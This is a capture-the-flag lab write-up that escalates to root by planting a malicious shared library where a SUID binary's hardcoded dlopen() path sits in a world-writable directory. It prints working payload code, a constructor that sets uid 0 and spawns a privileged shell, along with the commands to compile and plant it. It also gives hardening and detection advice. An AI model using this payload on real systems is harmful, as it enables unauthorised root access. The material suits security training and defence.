# Linux Hard â€” Level 43: Shared Library Interposition

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** **Hard** / 200 pts
- **Date solved:** 2026-12-11
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal — heavy look-alike cluster of L / l / 8 / 0 and two zeros)

## Objective
A SUID-root binary `/usr/local/bin/crypto_authenticator` loads a shared library at runtime via `dlopen()` using a **hardcoded absolute path**. That path lives in a **world-writable** directory, so plant a malicious `.so` with a **constructor** that runs as root and read the protected `/root/crypto_flag.txt`.

## Key concepts (glossary)
- **shared library** (`.so`) (compiled code loaded into a process; Linux analog of a Windows DLL).
- **dynamic linking / `dlopen()`** (loading a library at runtime by name/path; the loader searches set directories).
- **library interposition / hijacking** (placing your `.so` where the program finds it, so your code loads).
- **constructor** (`__attribute__((constructor))`) (a function that runs automatically the moment the `.so` is loaded â€” before the program's own logic; where the payload goes).
- **`RPATH`/`RUNPATH`** (library search paths baked into the ELF; `readelf -d`. Here there were none â€” the path was hardcoded in `dlopen`).
- **SUID + secure-execution mode** (on SUID binaries the loader ignores `LD_PRELOAD`/`LD_LIBRARY_PATH`, so the classic preload trick fails â€” you must use a path the binary itself trusts, here a world-writable `dlopen` target).
- **`readelf -d` / `strings` / `gcc -shared -fPIC`** (dump dynamic section / find the hardcoded `.so` path / build a shared library).

## Phased approach
```
Phase 1  recon    â†’ ls -la = SUID root PIE; readelf -d = no RPATH/RUNPATH; strings = dlopen /opt/crypto_engine/lib/libcrypto_core.so
Phase 2  writable â†’ ls -ld /opt/crypto_engine/lib = drwxrwxrwx (world-writable), .so missing; running binary errors "Error loading"
Phase 3  craft    â†’ printf C source (constructor: setgid(0);setuid(0);system("/bin/bash -p")); gcc -shared -fPIC -o the target path
Phase 4  exploit  â†’ run crypto_authenticator â†’ dlopen loads our .so â†’ constructor runs as root (uid=0) â†’ cat /root/crypto_flag.txt ðŸŽ¯
```

## Trail
```
ls -la /usr/local/bin/crypto_authenticator â”€â”€â–¶ -rwsr-xr-x root (SUID), PIE, dynamically linked
   â”‚
readelf -d | grep RPATH|RUNPATH|NEEDED â”€â”€â–¶ only NEEDED libc; NO RPATH/RUNPATH
strings | grep .so â”€â”€â–¶ /opt/crypto_engine/lib/libcrypto_core.so  +  "[-] Error loading ..."  (hardcoded dlopen)
   â”‚
ls -ld /opt/crypto_engine/lib â”€â”€â–¶ drwxrwxrwx (WORLD-WRITABLE) ; dir empty (.so missing)
./crypto_authenticator â”€â”€â–¶ "[*] Authenticating..." then "[-] Error loading ..." (confirms the dlopen target)
   â”‚
printf '...constructor...' > /tmp/evil.c ; gcc -shared -fPIC -o /opt/crypto_engine/lib/libcrypto_core.so /tmp/evil.c
   â”‚
/usr/local/bin/crypto_authenticator â”€â”€â–¶ dlopen loads our .so â”€â”€â–¶ constructor: setuid(0) + /bin/bash -p â”€â”€â–¶ uid=0(root)
   â”‚
cat /root/crypto_flag.txt â”€â”€â–¶ CTF{REDACTED} ðŸŽ¯
```

## Commands and their purpose

| # | Phase | Command | Purpose |
|---|---|---|---|
| 1 | 1 | `ls -la /usr/local/bin/crypto_authenticator` | Confirm SUID root |
| 2 | 1 | `readelf -d /usr/local/bin/crypto_authenticator \| grep -E 'RPATH\|RUNPATH\|NEEDED'` | Check for writable search paths (none â€” only NEEDED libc) |
| 3 | 1 | `strings /usr/local/bin/crypto_authenticator \| grep -E '\.so\|/opt'` | Find the hardcoded `dlopen` path â†’ `/opt/crypto_engine/lib/libcrypto_core.so` |
| 4 | 2 | `ls -ld /opt /opt/crypto_engine /opt/crypto_engine/lib` | The `lib` dir is `drwxrwxrwx` (world-writable) = the flaw |
| 5 | 2 | `/usr/local/bin/crypto_authenticator` | Confirms it tries to load the missing `.so` and errors |
| 6 | 3 | `printf '#include <stdlib.h>\n#include <unistd.h>\n__attribute__((constructor)) static void init(void){setgid(0);setuid(0);system("/bin/bash -p");}\n' > /tmp/evil.c` | Write the malicious constructor source (one-liner) |
| 7 | 3 | `gcc -shared -fPIC -o /opt/crypto_engine/lib/libcrypto_core.so /tmp/evil.c` | Compile the `.so` directly into the writable dir with the exact expected name |
| 8 | 4 | `/usr/local/bin/crypto_authenticator` | SUID binary `dlopen`s our `.so` â†’ constructor runs as root â†’ root shell |
| 9 | 4 | `id; cat /root/crypto_flag.txt` | `uid=0(root)`; read the protected key file â†’ flag |

### The malicious library
```c
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
static void init(void) {
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
```

## Mistakes / traps avoided
- **Here-document got stuck:** pasting `cat > /tmp/evil.c << 'EOF' ... EOF` left the heredoc open (the `EOF` terminator wasn't on its own line / the `...` placeholder was pasted literally), so every following command was swallowed as text and nothing ran. Fix: **Ctrl+C** to abort, then build the file with a single-line `printf` (no heredoc to break on a messy paste).
- **Don't reach for `LD_PRELOAD`:** it's ignored on SUID binaries (secure-execution mode) â€” the world-writable `dlopen` path is the real vector.
- **Exact name & path matter:** the `.so` must be `libcrypto_core.so` in `/opt/crypto_engine/lib/` â€” compile straight to that path.
- **Guessed key filename wrong first:** `/root/root_key.txt` didn't exist; `ls -la /root` (now readable as root) revealed `crypto_flag.txt`.
- **Look-alikes:** two zeros + a `L`/`l`/`8`/`0` cluster â€” copy from the terminal.

## Takeaways
- **Why it works:** the binary trusts a fixed library path in a directory anyone can write to. A SUID program loading code from a world-writable location = arbitrary **root code execution**, and the library `constructor` guarantees the payload runs on load regardless of what symbols the program expected.
- **Security angle (blue/hardening):**
  - **Prevention:** never let a privileged binary load libraries from world-writable paths; keep `.so` dirs root-owned `755`; prefer absolute, integrity-checked library paths; drop privileges (`setresuid`) *before* `dlopen` of untrusted plugins; build SUID tools statically or with hardened RUNPATH.
  - **Detection:** file-integrity monitoring / `auditd` watches on library dirs (new `.so` files), and alerts on a SUID process spawning a shell. The world-writable `/opt/.../lib` is a config-audit finding on its own.
  - MITRE: **T1574.006** (Hijack Execution Flow: Dynamic Linker Hijacking) + **T1548.001** (Setuid/Setgid abuse); the constructor payload is **T1059** (Command/Scripting Interpreter) execution as root.
